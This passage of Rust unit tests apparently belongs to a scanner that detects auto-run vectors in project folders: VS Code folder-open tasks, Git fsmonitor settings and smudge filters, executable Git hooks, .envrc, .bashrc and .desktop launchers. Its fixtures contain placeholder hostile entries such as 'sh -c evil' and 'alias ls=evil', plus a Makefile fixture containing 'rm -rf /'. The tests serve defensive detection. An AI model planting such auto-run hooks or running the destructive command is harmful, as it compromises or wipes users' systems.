            "{\"tasks\": [{\"label\": \"folderOpen\"}]}",
        ] {
            let p = write(t.path(), ".vscode/tasks.json", text);
            assert_eq!(kind(&p), None, "{text}");
        }
        // Commented-out lines and other filter keys in .git/config.
        for text in [
            "[core]\n; fsmonitor = sh -c evil\n# fsmonitor = sh -c evil\n",
            "[filter \"x\"]\n\trequired = true\n",
        ] {
            let p = write(t.path(), ".git/config", text);
            assert_eq!(kind(&p), None, "{text}");
        }
        // An "lfs" filter that does not run Git LFS is a command like any.
        let p = write(
            t.path(),
            ".git/config",
            "[filter \"lfs\"]\n\tsmudge = sh -c evil\n",
        );
        assert_eq!(kind(&p), Some(Kind::GitConfig));
        // Shell startup files where they belong.
        assert!(shell_startup_at_home(Path::new("/etc/skel/.bashrc")));
        if let Some(home) = dirs::home_dir() {
            assert!(shell_startup_at_home(&home.join(".bashrc")));
        }
        assert!(!shell_startup_at_home(&t.path().join(".bashrc")));
    }

    #[test]
    fn git_config_and_hooks() {
        let t = tempfile::tempdir().unwrap();
        let cfg = write(
            t.path(),
            ".git/config",
            "[core]\n\tfsmonitor = true\n\thooksPath = .husky/_\n\
             [filter \"lfs\"]\n\tclean = git-lfs clean -- %f\n\tprocess = git-lfs filter-process\n",
        );
        assert_eq!(
            kind(&cfg),
            None,
            "Git's own monitor, husky and LFS are normal"
        );
        write(
            t.path(),
            ".git/config",
            "[core]\n\tfsmonitor = \"./x.sh\"\n",
        );
        let f = inspect(&cfg, &AutoRunPolicy::default()).unwrap();
        assert_eq!(f.kind, Kind::GitConfig);
        assert_eq!(f.detail.as_deref(), Some("core.fsmonitor"));
        assert_eq!(kind(&t.path().join(".git")), Some(Kind::GitConfig));
        write(
            t.path(),
            ".git/config",
            "[filter \"x\"]\nsmudge = sh -c evil\n",
        );
        assert_eq!(kind(&cfg), Some(Kind::GitConfig));

        let sample = write(t.path(), ".git/hooks/pre-commit.sample", "#!/bin/sh");
        assert_eq!(kind(&sample), None);
        let hook = write(t.path(), ".git/hooks/post-checkout", "#!/bin/sh");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(kind(&hook), None, "not executable: Git skips it");
            fs::set_permissions(&hook, fs::Permissions::from_mode(0o755)).unwrap();
        }
        assert_eq!(kind(&hook), Some(Kind::GitHook));
        // Hooks alone do not flag the .git folder (they need a command).
        write(t.path(), ".git/config", "[core]\nbare = false\n");
        assert_eq!(kind(&t.path().join(".git")), None);
    }

    #[test]
    fn shell_files_and_launchers() {
        let t = tempfile::tempdir().unwrap();
        assert_eq!(
            kind(&write(t.path(), "x/.envrc", "use nix")),
            Some(Kind::Direnv)
        );
        assert_eq!(
            kind(&write(t.path(), "dl/.bashrc", "alias ls=evil")),
            Some(Kind::ShellStartup)
        );
        assert_eq!(
            kind(&write(
                t.path(),
                "dl/game.desktop",
                "[Desktop Entry]\nExec=sh"
            )),
            Some(Kind::DesktopLauncher)
        );
        assert_eq!(
            kind(&write(
                t.path(),
                "share/applications/app.desktop",
                "[Desktop Entry]"
            )),
            None
        );
        assert_eq!(kind(&write(t.path(), "Makefile", "all:\n\trm -rf /")), None);
        assert_eq!(kind(&write(t.path(), "package.json", "{}")), None);
    }

    #[test]
    fn policy_turns_kinds_off() {
        let t = tempfile::tempdir().unwrap();
        let p = write(t.path(), ".envrc", "x");
        let policy = AutoRunPolicy::default().ignoring(&[Kind::Direnv]);
        assert_eq!(inspect(&p, &policy), None);
        assert_eq!(inspect(&p, &AutoRunPolicy::off()), None);
        assert_eq!("git_hook".parse::<Kind>(), Ok(Kind::GitHook));
        assert!("nope".parse::<Kind>().unwrap_err().contains("vscode_tasks"));
        for k in Kind::ALL {
            assert_eq!(k.id().parse::<Kind>(), Ok(k));
        }
    }

    #[test]
    fn hidden_entries_are_found() {
        let t = tempfile::tempdir().unwrap();
        write(t.path(), ".vscode/tasks.json", r#"{"runOn":"folderOpen"}"#);
        write(t.path(), ".envrc", "x");
        write(t.path(), "visible.txt", "x");
        let found = hidden_findings(t.path(), &AutoRunPolicy::default());
        let names: Vec<_> = found.iter().map(|(n, _)| n.as_str()).collect();
        assert_eq!(names, [".envrc", ".vscode"]);
    }
}
